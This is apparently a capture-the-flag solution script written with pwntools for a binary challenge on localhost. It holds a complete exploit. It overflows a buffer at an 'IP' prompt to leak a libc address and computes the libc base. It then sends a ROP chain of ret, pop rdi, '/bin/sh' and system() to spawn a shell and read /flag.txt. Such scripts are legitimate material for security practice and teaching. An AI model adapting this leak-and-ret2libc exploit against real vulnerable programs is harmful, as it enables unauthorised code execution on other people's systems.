from pwn import *
from os import path

# This allows call arguments to change the start method
def start(argv=[], *a, **kw):
    if args.GDB:
        return gdb.debug([exe.path] + argv, aslr=ASLR, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:
        if not IP or not PORT:
            print("The remote connection parameters have not been set.")
            exit(-1)
        return remote(IP, PORT, ssl=SSL, *a, **kw)
    else:
        return process([exe.path] + argv, aslr=ASLR, *a, **kw)
    
# This sets the pwntools logging level (error/warning/info/debug)
context.log_level = "error"
# This sets the terminal used for GDB
context.terminal = ["alacritty", "-e"]
# Using pwndbg
context.gdb_binary = "pwndbg"

# This tells GDB whether to use ASLR and sets the GDB commands
ASLR = False
gdbscript = """
continue
""".format(**locals())

# This finds the target binary
target = "build/challenge"
if not path.exists(target):
    print(f"Could not find the target binary: {target}")
    exit(-1)
exe = context.binary = ELF(target, checksec=False)

# This will automatically load the target libraries' symbols and patch it
# (to use the correct library and linker / to even work on NixOS)
libc_dir = "build/"
exe = context.binary = ELF.patch_custom_libraries(exe.path, libc_dir, suffix="_patched")
libc = exe.libc

# This sets the remote connection parameters
IP = "localhost"
PORT = 2337
SSL = False

# ===========================================================
#                    EXPLOIT FUNCTIONS
# ===========================================================

# ===========================================================
#                      EXPLOIT MAIN
# ===========================================================
if __name__ == "__main__":
    io = start()

    # Demonstrating finding the RIP offset
    # io.sendline(b"4")
    # io.sendline(cyclic(256))
    # io.sendline(b"1")
    # io.sendline(b"5")
    # pwn cyclic kaaalaaa -> 40 (5 * 8 aka 5 qwords)
    # (I used the saved RBP here accidentally but the RIP is right after it)

    # Leaking the libc base
    io.sendlineafter(b"> ", b"4")
    io.sendafter(b"IP: ", b"A"*(5*8))
    io.sendlineafter(b"PORT: ", b"1")
    io.recvuntil(b"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA")
    leaked_addr = unpack(io.recvline()[:-3], 8*6)
    libc_base = leaked_addr - 0x2a601
    info(f"libc base: {hex(libc_base)}")

    # Strings and gadgets
    # libc_base + 0x11b9fa + 1 - ret (to reallign the stack)
    # libc_base + 0x11b9fa - pop rdi; ret;
    # libc_base + 0x1db799 - "/bin/sh"
    # libc_base + 0x5c2e0 - system()

    ret = libc_base + 0x11b9fa + 1
    pop_rdi = libc_base + 0x11b9fa
    binsh_addr = libc_base + 0x1db799
    system_addr = libc_base + 0x5c2e0

    # Hijacking control flow
    payload = b""
    payload += b"A" * (5*8)
    payload += p64(ret)
    payload += p64(pop_rdi)
    payload += p64(binsh_addr)
    payload += p64(system_addr)

    io.sendlineafter(b"> ", b"4")
    io.sendafter(b"IP: ", payload)
    io.sendlineafter(b"PORT: ", b"1")
    io.sendlineafter(b"> ", b"5")

    io.recvuntil(b"GOODBYE\n")

    io.sendline(b"cat /flag.txt")
    print(io.recv().decode())
